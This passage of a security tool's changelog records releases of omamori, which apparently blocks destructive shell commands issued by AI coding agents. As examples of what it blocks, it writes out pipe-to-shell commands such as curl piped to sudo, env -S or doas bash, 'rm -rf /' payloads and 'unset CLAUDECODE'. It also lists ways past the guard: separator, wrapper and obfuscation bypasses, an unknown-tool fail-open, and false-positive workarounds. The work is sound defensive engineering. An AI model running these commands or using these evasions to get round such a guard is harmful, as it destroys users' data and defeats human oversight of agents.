- Layer 2 meta-pattern false-positive on developer workflows (new in v0.9.7 SECURITY.md `## Known Operational Caveats`). Substring-match against the full Bash command string blocks legitimate workflows that *describe* protected configuration without modifying it (commit messages mentioning `audit.jsonl`, grep arguments containing `~/.claude/settings.json`, AI-review prompts that quote protected paths). Workarounds: `git commit -F`, contiguous-string splitting, AI-tool file-edit interfaces, Codex MCP. This is a known trade-off, not a bug.
- Static shell-word analysis cannot reach: obfuscated commands (base64, hex, variable expansion), runtime-constructed commands (`python -c`, `node -e`), heredoc content, alias / function overrides, redirection-dup stdin aliases (`source /dev/fd/N N<&0`). See SECURITY.md → Known Limitations section C.
- macOS-only. Linux / Windows are not supported in this release.

### PRs

- [#202](https://github.com/yottayoshida/omamori/pull/202) — `chore(deps): disable dependabot cargo ecosystem`. Cargo dependency updates are now manual; github-actions ecosystem narrow-config preserved per the v0.9.4 audit.
- [#204](https://github.com/yottayoshida/omamori/pull/204) — `feat(audit): Layer 2 hook deny audit append + wrapper-kind detection_layer`. Closes [#181](https://github.com/yottayoshida/omamori/issues/181) B-1 + C-1. Codex R1 → R5 all-legitimate Bug-fact (5 rounds, zero vacuous), exposed `feedback_phase2_shape_enumeration` discipline (root cause of the round inflation: failing to enumerate data shapes during Phase 2 detailed design).
- [#205](https://github.com/yottayoshida/omamori/pull/205) — `feat(install): auto-merge Claude Code settings.json + doctor verify + shim auto-sync`. Closes [#196](https://github.com/yottayoshida/omamori/issues/196). Codex R1 → R5 with subagent QA skip + 2 deferred items, merge GO confirmed by yotta. SECURITY.md `### Audit Log Read Access` placed under Defense Boundary (semantic precision over issue's suggested location).
- [#207](https://github.com/yottayoshida/omamori/pull/207) — `docs+ci: close #190 + #194 (doc cluster)`. Closes [#190](https://github.com/yottayoshida/omamori/issues/190) (4 P3 follow-ups) + [#194](https://github.com/yottayoshida/omamori/issues/194) (3 ACCEPTANCE_TEST.md doc fixes) + plan-driven SECURITY.md `## Known Operational Caveats` addition. Codex R1=Block (6 Bug-fact, including a P0 catching dangerous `unset CLAUDECODE` advice in §前提 that would have made S-1 / S-6 / T-1 actually delete `/`) → R2=Approve natural stop.
- [#208](https://github.com/yottayoshida/omamori/pull/208) — `test+ci: close #187 (test-strengthening cluster)`. Closes [#187](https://github.com/yottayoshida/omamori/issues/187) (4 P3 test-quality). Codex R1=Block (3 Bug-fact, including a P0 catching tamper tests' false confidence — they verified the raw signal but never invoked `verify_chain`, the actual detector) → R2=Approve natural stop. Lib tests 655 → 658 (+3 chain tamper class tests with `verify_chain` detector E2E pin).

## [0.9.6] - 2026-04-26

**Summary**: Shell-Layer Hardening Phase 2 ([#146](https://github.com/yottayoshida/omamori/issues/146) P2) + structure-based unknown-tool routing ([#182](https://github.com/yottayoshida/omamori/issues/182)) + observable fail-open with `audit unknown` / `doctor` 30-day line. Closes the v0.9.5-deferred `env -S 'bash -e'` / `bash -c 'source /dev/stdin'` pipe-RHS gaps, the net-new-in-v0.9.6 `doas` / `pkexec` privilege-escalation wrapper closure (PR2 scope 7), and the newly-identified `HookInput::UnknownTool` short-circuit-allow (Codex adversarial-review ② A-2, #182) that bypassed the full pipeline on any tool name omamori did not recognise. Cross-layer Layer 1 → Layer 2 implication pinned via 256-case `proptest` (#146 P1-4); the v0.9.5 Ubuntu CI quarantine ([#164](https://github.com/yottayoshida/omamori/issues/164)) is resolved structurally via [#183](https://github.com/yottayoshida/omamori/pull/183); README and SECURITY restructured for navigation. Runtime behavior is otherwise unchanged — omamori remains macOS-only.

### Added

- **`omamori audit unknown`** subcommand. Surfaces every `unknown_tool_fail_open` event in the audit log, paginated like `audit show` (`--last N`, `--json`); defaults to `--all` so review is complete by default. This is the user-facing review endpoint paired with the on-call stderr hint emitted at every unknown-shape invocation — an answer to "review what?".
- **`omamori audit show --action <name>`**. Generic exact-match filter on the `action` field; `audit unknown` is sugar over this.
- **`omamori doctor` "Last 30 days" line**. When the audit log carries any `unknown_tool_fail_open` events from the last 30 days, doctor surfaces the count and points at `omamori audit unknown`. Skipped when zero so doctor stays quiet on healthy installs.

### Changed

- **Unknown / forward-compat tools now route by `tool_input` shape, not `tool_name`** ([#182](https://github.com/yottayoshida/omamori/issues/182)). The previous `HookInput::UnknownTool` branch unconditionally allowed any tool whose name omamori did not recognise — meaning a provider-side rename (Claude Code → Cursor → Codex → next-week's CLI) of a write or exec tool would silently bypass Layer 2 protection. The hook now inspects `tool_input` field structure independently of the tool name: a `command`/`cmd` string routes through the full Bash pipeline; a `file_path`/`path` string routes through FileOp / protected-path checks; a `url` string is treated as read-only (allowed); anything else falls through to an *observable* fail-open. Wrong-type routing fields (e.g. `command: 42`) now fail closed rather than dropping into the unknown branch.
- **Observable fail-open for genuinely unknown shapes**. When a tool's `tool_input` matches none of the recognised shapes, omamori still allows the call (we keep user workflow alive rather than starting to block unreviewed tools retroactively), but the silence is gone: stderr now carries a one-line hint pointing at the new review surface, and an `unknown_tool_fail_open` event is appended to the audit chain. The `tool_input` payload structure (number of recognised top-level keys) is recorded so an analyst can see at a glance whether the tool sent zero fields, one field, or many. No `CHAIN_VERSION` bump — this introduces new values for the existing `action` field (`"unknown_tool_fail_open"`) and `detection_layer` field (`"shape-routing"`); parsers that don't recognise the values treat them as opaque.

### Security

- **Pipe-RHS bypass closures (Shell-Layer Hardening Phase 2)** ([#184](https://github.com/yottayoshida/omamori/pull/184), #146 P2). Three additional pipe-to-shell evasion surfaces blocked: `curl URL | env -S 'bash -e'` split-string form (PR2 scope 5, coarse-rule closure regardless of STRING contents), `curl URL | bash -c 'source /dev/stdin'` shell-launcher form with inner `source` / `.` (POSIX dot) builtin reading `/dev/stdin` / `/dev/fd/0` / `/proc/self/fd/0` (PR2 scope 6, layered on the v0.9.5 coarse pipe-RHS rule), and `curl URL | doas bash` / `curl URL | pkexec bash` privilege-escalation wrappers (PR2 scope 7). Legitimate use cases stay Allow (`env -S` shebang lines, `bash -c 'source /dev/stdin' < file` non-pipe redirect, `doas -u user <non-shell-cmd>` FP-pinned). See SECURITY.md → Known Limitations table A and `tests/hook_integration.rs` corpus entries `pipe-wrapper-evasion-env-dash-s-block` / `pipe-launcher-source-stdin-block` / `pipe-wrapper-evasion-doas-block` / `pipe-wrapper-evasion-pkexec-block`.
- **Forward-compat fail-open closed** ([#182](https://github.com/yottayoshida/omamori/issues/182), Codex adversarial-review ② A-2 critical). Before this change, a hostile or merely renamed tool could carry a payload like `{"tool_name":"FuturePlanWriter","tool_input":{"command":"/bin/rm -rf /"}}` and the entire shell pipeline (meta-pattern detection, env-tampering checks, unwrap stack) would never run because `HookInput::UnknownTool` short-circuited to allow. Equivalent payloads now Block at exit code 2.

### For users

- No config or installation change. macOS-only.
- **Protection guarantee is unchanged**: any payload carrying a recognised dangerous shape (`command`/`cmd`/`file_path`/`path`) still routes through the full pipeline regardless of `tool_name`. The new `unknown_tool_fail_open` events are observability noise on legitimate tools whose `tool_input` shape is not yet in the catalogue, not a regression in protection.
- Existing audit logs continue to verify against the same hash chain; `CHAIN_VERSION` is unchanged. `omamori audit verify` should pass after upgrading.
- If you have downstream tooling parsing audit JSON: **filter on `action == "unknown_tool_fail_open"` first** to isolate these events from your existing aggregations. Within those events, `result` is `"allow"`, `detection_layer` is `"shape-routing"`, and `command` / `target_count` are borrowed columns (carrying `tool_name` and `tool_input` top-level key count respectively); aggregations across action types over either column will be skewed. Dedicated columns are tracked for a future omamori release.

### For contributors (CI)

- **Ubuntu CI quarantine resolved structurally** ([#183](https://github.com/yottayoshida/omamori/pull/183), closes #164): The v0.9.5 `#[serial_test::serial]` quarantine on `context::tests::multi_target_*` is now resolved by threading an explicit base directory through `normalize_path` via new `pub(crate)` helpers (`normalize_path_with_base` / `resolve_path_with_base` / `evaluate_context_with_base`). Context tests no longer depend on process-wide CWD; Ubuntu `Test` CI no longer needs serial-test annotations on these paths.
- **Structural test quality migration** ([#186](https://github.com/yottayoshida/omamori/pull/186), refs #146 scope 4): 4 structural array-shape tests (`meta_patterns_cover_*`) migrated from internal-array assertions into the `tests/hook_integration.rs` E2E corpus where they pin observable Block / Allow behavior. Audit chain hash tests are now pinned against golden hex vectors instead of self-verifying helpers, eliminating the `(if helper passes) ⟹ (test passes)` tautology.

### Docs

- **README philosophy flip** ([#191](https://github.com/yottayoshida/omamori/pull/191)): the philosophy block is surfaced before Quick Start so first-time readers see the *why* before the *how*.
- **README H2 hierarchy compressed from 13 to 9** ([#192](https://github.com/yottayoshida/omamori/pull/192)): Quick Start purified, tool compatibility consolidated, a Real-world Effect section added, and Scope and Limitations merged. First-time-reader navigation cost is reduced without losing detail.
- **`SECURITY.md` "How to read this document" navigation table** ([#192](https://github.com/yottayoshida/omamori/pull/192)): a role-based reading-order table at the top of the file (operator / security researcher / contributor), deep-linking each role's recommended path through the principal sections (Security Model / Design Invariants / Bypass Corpus Testing / Audit Log / AI-assisted Contribution Invariants / etc.) so readers can jump to the path appropriate for their use case without scrolling.
- **`SECURITY.md` Known Limitations 3-way split** ([#191](https://github.com/yottayoshida/omamori/pull/191)): the previously-mixed table is now grouped into (A) closures landed in the v0.9.x series, (B) out-of-scope by design decision, and (C) structural limits of static shell-word analysis — so readers can distinguish a closure-pending row from a scope-by-design or static-analysis-bound row.
- **`docs/dogfood/2026-04-23-codex-notion-mcp-reauth.md` translated to English** ([#192](https://github.com/yottayoshida/omamori/pull/192)) per the repo's English-default documentation convention.

### Known limitations (carried into a future release)

The recognised shape catalogue (`command`/`cmd`/`file_path`/`path`/`url`) is intentionally narrow in this release. Several known-good Claude Code tools — `NotebookEdit` (`notebook_path`), `Task` (`subagent_type`/`prompt`), `TodoWrite` (`todos`), `WebSearch` (`query`), and similar — currently land in the unknown branch and emit a fail-open event on every invocation. Practical implications:

- `omamori audit unknown` and `omamori doctor`'s 30-day count are an **upper bound on adversarial activity, not a lower bound** — they include this routine legitimate-tool noise. Treat the count as a drift indicator: a sudden spike or an unfamiliar tool name is the actionable signal, not a steady non-zero baseline.
- The protection guarantee is **unchanged**: payloads carrying a recognised dangerous shape (`command`/`cmd`/`file_path`/`path`) reach the full pipeline regardless of `tool_name`. The noise is an observability artefact, not a hole in the routing.
- `target_count` and `command` borrow existing audit columns with adjusted semantics for `unknown_tool_fail_open` events specifically; downstream analytics that aggregate either column across action types will see skewed distributions. Filter by `action` first.

A future omamori release will widen the shape catalogue, add dedicated audit columns, ship opt-in `strict-mode` (fail-closed on unrecognised shapes), and add session-level stderr dedup. See `SECURITY.md` → "Scope: unknown / new tools" for the full trade-off.

### PRs

- [#183](https://github.com/yottayoshida/omamori/pull/183) — `refactor(context): thread explicit base through normalize_path stack`. Adds `normalize_path_with_base` / `resolve_path_with_base` / `evaluate_context_with_base` `pub(crate)` helpers so context tests no longer depend on process-wide CWD; releases the `multi_target_*` Ubuntu CI quarantine added in v0.9.5. Closes #164.
- [#184](https://github.com/yottayoshida/omamori/pull/184) — `feat(unwrap): Shell-Layer Hardening Phase 2 (scope 5+6+7)`. Closes pipe-RHS bypass surfaces across `env -S 'bash -e'` split-string form (scope 5), `bash -c 'source /dev/stdin'` shell-launcher form (scope 6, source/`.` builtin only — eval/exec carry to v0.9.7), and `doas` / `pkexec` privilege-escalation wrappers (scope 7). Subagent rounds 1 and 2 caught a raw-state gate-violation in the initial fix that reintroduced a different bypass via helper rename / caller mismatch — captured as the `feedback_fix_creates_new_bypass` discipline. Refs #146 P2.
- [#185](https://github.com/yottayoshida/omamori/pull/185) — `feat(tests): argument reordering corpus (scope 1 only)`. Adds the argument-reordering corpus for #146 P1-2. Scope 2 (`${IFS}` / ANSI-C `$'...'` / brace `{,}`) is **withdrawn** from v0.9.6: a narrow patch was rejected in favour of a structural `ObfuscatedExpansion` enum unification, promoted to #176 for v0.10.0. Refs #146 P1-2.
- [#186](https://github.com/yottayoshida/omamori/pull/186) — `test: structural test quality (#146 scope 4)`. Migrates 4 structural array-shape tests (`meta_patterns_cover_*`) into the `hook_integration.rs` E2E corpus, pins audit chain hash tests against golden hex vectors instead of self-verifying helpers, and documents the parse-result-layer rationale in-file for `unwrap` tests. 5 Codex rounds and a Claude proxy second pass; surfaced the `behavioral-pin-isolation` skill (1 fixture = 1 pattern isolate) and the `codex-proxy-review-operation` skill. Refs #146 scope 4.
- [#188](https://github.com/yottayoshida/omamori/pull/188) — `test(property): cross-layer Layer 1 → Layer 2 property test (#146 P1-4)`. Pins the one-way implication "Layer 1 destructive ⟹ Layer 2 Block" with a 256-case `proptest 1.11`, covering 6 destructive built-in rules × 14 wrapper variants. Trust boundary made structural via `#[cfg(test)]` gate on `check_command_for_hook_with_rules` — the hermetic helper does not exist in the released binary. Lib tests 595 → 600. Refs #146 P1-4 / #187 (deferred to v0.9.7).
- [#189](https://github.com/yottayoshida/omamori/pull/189) — `feat(hook): structure-based routing for unknown tools (#182)`. Replaces the old `HookInput::UnknownTool` short-circuit-allow with structure-based routing on `tool_input` shape (`command`/`cmd` → Bash pipeline, `file_path`/`path` → FileOp, `url` → read-only allow, otherwise observable fail-open). Adds `audit unknown` / `audit show --action` / `doctor` 30-day-line as the user-facing review surface. 6 rounds (Codex R1-R3 + Claude proxy R4-R6). Defers 4 P3 findings to #190. Closes #182.
- [#191](https://github.com/yottayoshida/omamori/pull/191) — `docs(release): philosophy flip + Known Limitations 3-way split`. README narrative restructure (philosophy block surfaced before Quick Start), `SECURITY.md` Known Limitations split into (A) closures landed in the v0.9.x series, (B) out-of-scope by design decision, and (C) structural limits of static shell-word analysis, and CHANGELOG `### Security` narrative balance fix (the prior PR6-bias under-represented PR2's pipe-RHS work). Codex R1-R3 + Claude proxy R4 (4 rounds total); proxy R4 surfaced the narrative-balance gap. Doc-only.
- [#192](https://github.com/yottayoshida/omamori/pull/192) — `docs: README 9-H2 restructure + SECURITY navigation + dogfood EN`. README compressed from 13 H2 to 9 H2 (Quick Start purification, Tool Compatibility consolidation, new Real-world Effect section, Scope and Limitations consolidation), `SECURITY.md` top-of-file navigation block, `docs/dogfood/2026-04-23-codex-notion-mcp-reauth.md` translated to English, and a narrative-gluing fix that resolved PR7 proxy R4 P3-1 and P3-2. Doc-only.

## [0.9.5] - 2026-04-20

**Summary**: Security patch ([#146](https://github.com/yottayoshida/omamori/issues/146) P1-1) + Ubuntu CI quarantine ([#164](https://github.com/yottayoshida/omamori/issues/164)) + docs refresh ([#167](https://github.com/yottayoshida/omamori/issues/167)). Closes the documented `curl URL | env bash` / `curl URL | sudo bash` wrapper-evasion gap. Runtime behavior is otherwise unchanged — omamori remains macOS-only.

### Security

- **Pipe-to-shell with transparent wrappers now blocked** ([#170](https://github.com/yottayoshida/omamori/pull/170), #146 P1-1): `curl URL | env bash`, `curl URL | sudo bash`, and equivalent patterns with `nice`, `timeout`, `nohup`, `exec`, `command` wrappers are blocked at Layer 2. Coverage includes chained wrappers (`sudo env bash`), absolute-path variants (`/usr/bin/env`, `/bin/sudo`), stdin-mode flags (`-s`, bare `-`, `/dev/stdin`), option-value pairs (`-O extglob`, `-o errexit`, `--rcfile /tmp/rc`), grouped short options (`-la argv0`, `-pv`), and bash's `|&` (stdout+stderr pipe). The gap was previously documented in v0.9.4 `SECURITY.md` and in `src/unwrap.rs::tests::{curl_pipe_env_bash_not_yet_blocked,echo_pipe_sudo_bash_not_yet_blocked}`; those tests are now flipped to assert `BlockReason::PipeToShell`. Implementation reorders pipe-to-shell classification to run before `unwrap_transparent`, with explicit wrapper list synced to the transparent-unwrap list (same 7 wrappers). Info-only flags (`--version`, `--help`, `--dump-strings`, `--dump-po-strings`, `--rpm-requires`, `-D`) and positional script paths (`bash script.sh`, `env VAR=1 bash script.sh`) remain Allow. Block reason text is unchanged (`pipe to shell interpreter`) so AI agents reading the error message cannot iterate to the next wrapper kind — wrapper-kind surfacing is tracked as a v0.9.6 audit-only logging addition.

### For users

- No config or installation change required. macOS-only. If you were relying on the v0.9.4 known-gap behavior, `curl URL | env bash` now fails closed at Layer 2.

### For contributors (CI)

- **Ubuntu CI leg quarantined** ([#168](https://github.com/yottayoshida/omamori/pull/168), #164): `context::tests::multi_target_all_regenerable_downgrades` and its neighbor `multi_target_protected_wins_over_regenerable` are now annotated `#[serial_test::serial]`. Root cause is a process-wide CWD dependency in `normalize_path()` shared with the `git_context_*` family that mutates CWD via `env::set_current_dir`. This patch is a targeted quarantine, not a structural fix — threading an explicit base dir through `normalize_path` is tracked as a v0.9.6 follow-up. Ubuntu `Test` flakes across v0.9.4 PRs #162 and #163 (the latter with zero Rust changes) were driven by this interaction; re-run loops on Ubuntu should now indicate real regressions.

### Docs

- **`ACCEPTANCE_TEST.md` errata fixed** ([#169](https://github.com/yottayoshida/omamori/pull/169), #167): Prerequisites now require `export CLAUDECODE=1` before Layer 2 / Tamper / Doctor / Audit items, with a leading Warning box explaining that shim only activates with an AI env var detected. Without this, plain-terminal runs silently destroy test files instead of being blocked. A-2 audit log path corrected from `~/.omamori/audit/` to the actual `~/.local/share/omamori/audit.jsonl` (XDG Base Directory). D-3 / D-4 document the intentional `omamori explain` self-defense block under Claude Code (DI-8) and provide a copy-paste `omamori hook-check --provider claude-code` dry-run as the equivalent verdict source. Layer 2 section now includes H-5 / H-6 manual checks for `curl | env bash` and `curl | sudo bash` matching the #146 P1-1 scope. AI-generated test count updated from `490件` to `544件` (post-v0.9.4).
- **`SECURITY.md` Known Limitations refreshed** ([#169](https://github.com/yottayoshida/omamori/pull/169)): `curl URL | env bash` / `sudo bash` rows updated to "Closed in v0.9.5" with explicit wrapper coverage list. `export -n CLAUDECODE` row corrected — it has been blocked since v0.9.2 Phase 1B token detection; the prior "undetectable" claim was stale. `env -S 'bash -e'` (split-string), `bash -c 'source /dev/stdin'` (stdin-consuming inner), and the `source`/`eval`/interpreter family are newly documented as pending for v0.9.6.

### Known limitations (carried into v0.9.6)

- **`normalize_path()` CWD dependency** (structural follow-up to #164): 14 other CWD-read tests in `context::tests` are not `#[serial_test::serial]`. If a future refactor introduces similar races, a structural fix threading an explicit base dir is required.
- **`env -S 'bash -e'` split-string form**: env parses its quoted argument as its own command line; `shell-words` at the outer level does not split the inner content. Tracked as v0.9.6 follow-up to #146.
- **`bash -c 'source /dev/stdin'` and `source`/`eval`/interpreter family**: these read command bodies from stdin at runtime and are outside `SHELL_NAMES`. Expanding the list has real false-positive risk (`cat data | python -c 'parse'`) and requires product-level discussion.

### PRs

- [#168](https://github.com/yottayoshida/omamori/pull/168) — `test(context): quarantine multi_target_* with #[serial_test::serial]`. Closes #164.
- [#169](https://github.com/yottayoshida/omamori/pull/169) — `docs(acceptance,security): refresh acceptance test prerequisites and Known Limitations`. Closes #167.
- [#170](https://github.com/yottayoshida/omamori/pull/170) — `fix(unwrap): detect pipe-to-shell through transparent wrappers`. 8 rounds of Codex Phase 6-A adversarial review + 1 round of 6-B test adversarial review shaped the final surface (16 distinct fixes recorded in commit history). Refs #146 (P1-1 only).
- [#173](https://github.com/yottayoshida/omamori/pull/173) — `docs(readme): clarify Layer 2 pipe-to-shell wrapper coverage`. README's "How It Works" → "Layer 2 — Hooks" bullet expanded to add `sudo bash` as a second example and link to `SECURITY.md` for the full wrapper list. UX-designer reviewed.

## [0.9.4] - 2026-04-19

**Summary**: CI coverage + dependabot noise reduction. Adds a Linux + macOS CI matrix and a hook integration test suite so that Layer 2 regressions surface before merge on both OSes; extends `scripts/check-invariants.sh` with structural invariants that fire before `cargo test`; narrows the `github-actions` Dependabot ecosystem to monthly patch-only updates (security updates are independent per GitHub docs). Runtime behavior is unchanged — omamori remains macOS-only.

### For users

- No runtime behavior change. omamori still operates on macOS only; shim paths and trash integration remain macOS-specific.
- `SECURITY.md` Known Limitations now documents the `curl URL | env bash` / `curl URL | sudo bash` pipe-wrapper gap as an implementation gap (not a design limit); runtime fix is tracked in [#146 P1-1](https://github.com/yottayoshida/omamori/issues/146) for v0.9.5+.
- `README.md` has a new **Supported Platforms** section distinguishing Runtime (macOS only) from CI matrix (macOS + Ubuntu), so contributors and installers see accurate information at the same point in the file.

### For contributors (CI)

- CI `test` and `clippy` now run on a `matrix: [macos-latest, ubuntu-latest]` (PR #162). `fail-fast: false` + `continue-on-error: false` — both OS legs must pass to merge. `fmt`, `publish-dry-run`, and `msrv` stay macOS-only to contain CI wall-clock time.
- New `tests/hook_integration.rs` (PR #162): table-driven 8-category corpus (allow baseline / direct-path bypass / `unset` / `env -u` / `export -n` / `VAR=` / compound separator / false-positive guard) plus dedicated tests for exit-code-2 pin, wrapper invariants (`set -eu` and `exit $?` must be present), and malformed/empty stdin fail-close. Spawns the installed hook script via `/bin/sh` with `PATH` injection so the full `installer → wrapper → hook-check` chain is exercised — the path contributor machines actually run.
- `scripts/check-invariants.sh` extended with structural invariants #6/#7/#8 (PR #163): hook integration shape (corpus must include both `Decision::Allow` and `Decision::Block`, zero `#[ignore]`, no `#[cfg(target_os)]`), `render_hook_script` contract (function body must retain `cat | omamori hook-check`, `set -eu`, `exit $?` — body-scoped to avoid false-pass against historical test fixtures elsewhere in `installer.rs`), and CODEOWNERS explicit-path validation (awk-based: non-comment line, path as first token, at least one `@owner` on the same line).
- `.github/CODEOWNERS` now lists `/tests/`, `/tests/hook_integration.rs`, `/fuzz/fuzz_targets/`, `/scripts/check-invariants.sh`, and `/src/unwrap.rs` as explicit security-critical paths (PR #163). The default `* @yottayoshida` line still covers them, but explicit entries survive future changes to the wildcard and surface the ownership intent to PR reviewers.

### Maintenance

- Dependabot `github-actions` ecosystem narrowed (PR #160): `schedule.interval` `weekly` → `monthly`, `open-pull-requests-limit` `5` → `2`, and `ignore: version-update:semver-major` + `semver-minor` on all deps. Cargo ecosystems (root + `/fuzz`) remain unchanged at weekly grouped minor + patch. Security updates are **unaffected** by the `ignore` rules per [GitHub docs](https://docs.github.com/en/code-security/dependabot/dependabot-security-updates/about-dependabot-security-updates): *"There is no interaction between the settings specified in the `dependabot.yml` file and Dependabot security alerts."* `SECURITY.md` now includes an annual audit procedure for this narrow config.
- `SECURITY.md` AI-assisted Contribution Invariants section gains a new *Dependabot narrow configuration audit (v0.9.4+)* subsection documenting the annual verification procedure for the narrowed config's security-update reachability.

### Known flakes (carried into v0.9.5)

- `context::tests::multi_target_all_regenerable_downgrades` intermittently fails on the `Test (ubuntu-latest)` leg with the same signature (`left: None, right: Some(LogOnly)` at `src/context.rs:681`). Reproduced with zero Rust changes across PR #162 and PR #163 initial pushes — ordering-dependent between context tests. Re-run passes. Tracked as [#164](https://github.com/yottayoshida/omamori/issues/164) with `#[serial_test::serial]` as the low-effort fix candidate.

### PRs

- [#160](https://github.com/yottayoshida/omamori/pull/160) — dependabot narrow (`github-actions` monthly patch-only). Closes #159.
- [#162](https://github.com/yottayoshida/omamori/pull/162) — hook integration tests + Linux CI matrix.
- [#163](https://github.com/yottayoshida/omamori/pull/163) — structural invariants #6/#7/#8 + CODEOWNERS explicit paths.
- [#165](https://github.com/yottayoshida/omamori/pull/165) — document `curl | env bash` / `curl | sudo bash` implementation gap in SECURITY.md.

## [0.9.3] - 2026-04-17

**Summary**: Repository structure & SCM hygiene hardening (#147). A six-PR supply-chain series that makes `cargo install omamori --locked` reproducible, pins every CI action to a 40-char SHA, installs a deny-by-default allowlist for tarball contents, and flips the SECURITY.md *AI-assisted Contribution Invariants* from "intended" to mechanically enforced.

### Security (supply-chain)

- **Invariant #1: reproducible installs** — `Cargo.lock` is now tracked. All CI `cargo` invocations run with `--locked`. (PR #150)
- **Invariant #2: pinned actions** — every `uses:` in `.github/workflows/*` pinned to a 40-char SHA with a `# vX.Y.Z` comment. `action-pin-check` is a **CI gate**: all third-party-action jobs declare `needs: action-pin-check`, so no external action executes until pinning has been validated. (PR #151)
- **Invariant #3: enforced ignores** — `.gitignore` now audited via `git check-ignore` probes (not grep), so a `!pattern` negation cannot silently disable a required ignore rule. (PR #151)
- **Invariant #4: deny-by-default tarball** — `Cargo.toml include = [...]` allowlist drops the crates.io tarball from 58 files to 42, excluding `.github/*`, `scripts/*`, `rust-toolchain.toml`, `CONTRIBUTING.md`, `.editorconfig`, `.gitattributes`, `demo.svg`, `ACCEPTANCE_TEST.md`, `.gitignore`. `crate-contents-guard` enforces a **strict allowlist** (not denylist) at CI time; paths not on an explicit allow list fail the build. (PR #156)
- **Invariant #5: `--locked` everywhere** — enforced structurally via the invariants-check CI job. (PR #151)
- **Pinned cargo installs** — `cargo install cargo-tarpaulin` replaced by `taiki-e/install-action@v2.75.16` + `tool: cargo-tarpaulin@0.35.2` + `fallback: none`. `cargo-fuzz` pinned to `0.13.1` with `--locked`. (PR #155)
- **Fuzz artifact cap** — `retention-days: 7` on crash artifacts to avoid indefinitely advertising unpublished vulnerabilities (threat T9/M8). (PR #156)

### Added

- `.github/CODEOWNERS`, `.github/PULL_REQUEST_TEMPLATE.md`, `.github/dependabot.yml` (weekly grouped minor/patch for cargo + github-actions)
- `.editorconfig`, `.gitattributes`
- `CONTRIBUTING.md` — branch naming ladder, repository/automation map, SHA pin policy, `feat/*` migration schedule (legacy `feature/*` accepted until 2026-05-15)
- `SECURITY.md` — new *AI-assisted Contribution Invariants (v0.9.3+)* section. Five load-bearing invariants framed as mechanically-checked rules; rejecting any of them is treated as a security change, not a cleanup.
- `rust-toolchain.toml` — stable pin for dev + non-fuzz CI jobs. Fuzz (nightly) is intentionally not bound.
- `scripts/pre-pr-check.sh`, `scripts/pre-release-check.sh`
- `scripts/check-lockfile-regressions.sh` — detects direct-dep version downgrades via `cargo metadata --locked` + `git worktree` materialization of BASE (disambiguates same-named lockfile entries via package IDs).
- `scripts/check-action-pins.sh` — YAML-aware validator for SHA pinning. Covers step-level `jobs[].steps[].uses` and job-level reusable workflows; matches on parsed ref tokens so a comment like `@v4 # @<40hex>` cannot false-pass.
- `scripts/check-crate-contents.sh` — strict allowlist guard over `cargo package --list` output + binary-file MIME detection.
- `scripts/check-invariants.sh` — `python3 tomllib` structural check on `package.include`, plus `git check-ignore` probes.
- CI jobs: `action-pin-check` (gate), `invariants-check`, `crate-contents-guard`, `lockfile-sanity`.

### Changed

- MSRV unchanged at 1.92.
- Removed from crate tarball (16 files, all developer-only): `.github/*`, `scripts/*`, `rust-toolchain.toml`, `CONTRIBUTING.md`, `.editorconfig`, `.gitattributes`, `demo.svg`, `ACCEPTANCE_TEST.md`, `.gitignore`.

### Internal

- 6 PRs: #149 governance → #150 Cargo.lock → #151 SHA pin + gate → #155 cargo install pin → #156 artifact guard → this release.
- 14 Codex adversarial-review findings resolved across the series.
- New /develop process artifact: plan file `.claude/plans/2026-04-17-v093-repo-hygiene.md` (local, untracked).

### Found By

Codex (GPT-5.3) adversarial-review per PR + /plan Phase 3/5 Codex rounds. Plan authored by Claude (Opus 4.7) with two-round Codex adversarial-review before /develop.

## [0.9.2] - 2026-04-16

**Summary**: Security patch — fix three confirmed hook bypass vulnerabilities discovered by Codex adversarial test review. All bypasses are Layer 2 (hook) only; Layer 1 (PATH shim) was not affected.

### Security

- **DI-11: Command separator normalization** (#144): `normalize_compound_operators` now treats unquoted `\n`, `\r`, `\r\n` as command separators (equivalent to `;`), and space-separates single `&` (background operator) while preserving `&>`, `>&`, and `2>&1` redirects. `split_on_operators` now treats `&` as a segment boundary. Previously, `echo ok\nrm -rf /` and `echo x & rm -rf /` bypassed Layer 2 detection.

- **DI-12: Token-level env var tampering detection** (#145): Phase 1 meta-pattern check split into Phase 1A (string-level, path/config patterns) and Phase 1B (token-level, env var patterns). Phase 1B uses `shell_words::split` after `normalize_compound_operators` for whitespace normalization and quote awareness, with `is_command_position()` to prevent false positives on arguments and quoted strings. Detects `unset`, `env -u`, `export -n` (both separated and combined forms like `-uVAR`), and `VAR=` assignment. Previously, `unset  CLAUDECODE` (double space) and `unset\tCLAUDECODE` (tab) bypassed detection.

### Changed

- `blocked_command_patterns()` renamed to `blocked_string_patterns()` — env var patterns moved to token-level Phase 1B detection.
- `PROTECTED_ENV_VARS` constant added to `installer.rs` for centralized env var list.
- `is_env_assignment()` and `normalize_compound_operators()` promoted to `pub(crate)` for Phase 1B reuse.

### Internal

- Tests: 490 → 538 (+48 new tests for security fixes, adversarial coverage, and benign regression)
- Adversarial test review process established: Codex reviews Claude-written tests before merge (Phase 6-B in `/develop`)

### Found By

Codex (GPT-5.3) adversarial test review + Claude (Opus 4.6) CLI reproduction + 2-round Codex plan review.

## [0.9.1] - 2026-04-14

### Fixed

- Remove 3 stray files from crate package that were accidentally tracked in git: `.claude/plans/` (old plan), `PLAN.md`, `investigation/` (old PoC notes). No code changes.

## [0.9.0] - 2026-04-14

**Summary**: "UX Revolution" — two new commands (`doctor`, `explain`) that transform the user experience from "something broke" to "fix it" and from "why was I blocked?" to "here's why."

### Added

- **`omamori doctor`** (#117): Diagnose installation health. Shows only problems (or 3-line "all healthy" summary).
  - `--fix`: Auto-repair shims, hooks, config permissions, and baseline. Repair order: install → hooks → chmod → baseline (DI-10).
  - `--verbose`: Show all check items (works in both healthy and unhealthy states).
  - `--json`: Structured JSON output for automation.
  - AI guard (DI-7): `--fix` is blocked in AI environments to prevent baseline normalization attacks.

- **`omamori explain -- <command>`** (#118): Simulate command evaluation through both defense layers without executing.
  - Shows Layer 1 (PATH shim) rule match + context override and Layer 2 (hook) meta-pattern/unwrap evaluation.
  - `--json`: Structured JSON output. `--config PATH`: Custom config for testing.
  - AI guard (DI-8): Blocked in AI environments to prevent oracle attacks.
  - Exit code: 0 = would be allowed, 2 = would be blocked (consistent with `hook-check`).

- **Block message hint line**: All block messages (shim + hook) now include `hint: run \`omamori explain -- <cmd>\` for details`.

- **`Remediation` enum**: Each integrity check item carries a suggested fix action (`RunInstall`, `RegenerateHooks`, `RegenerateBaseline`, `ChmodConfig`, `ManualOnly`). Foundation for `doctor --fix`.

### Security

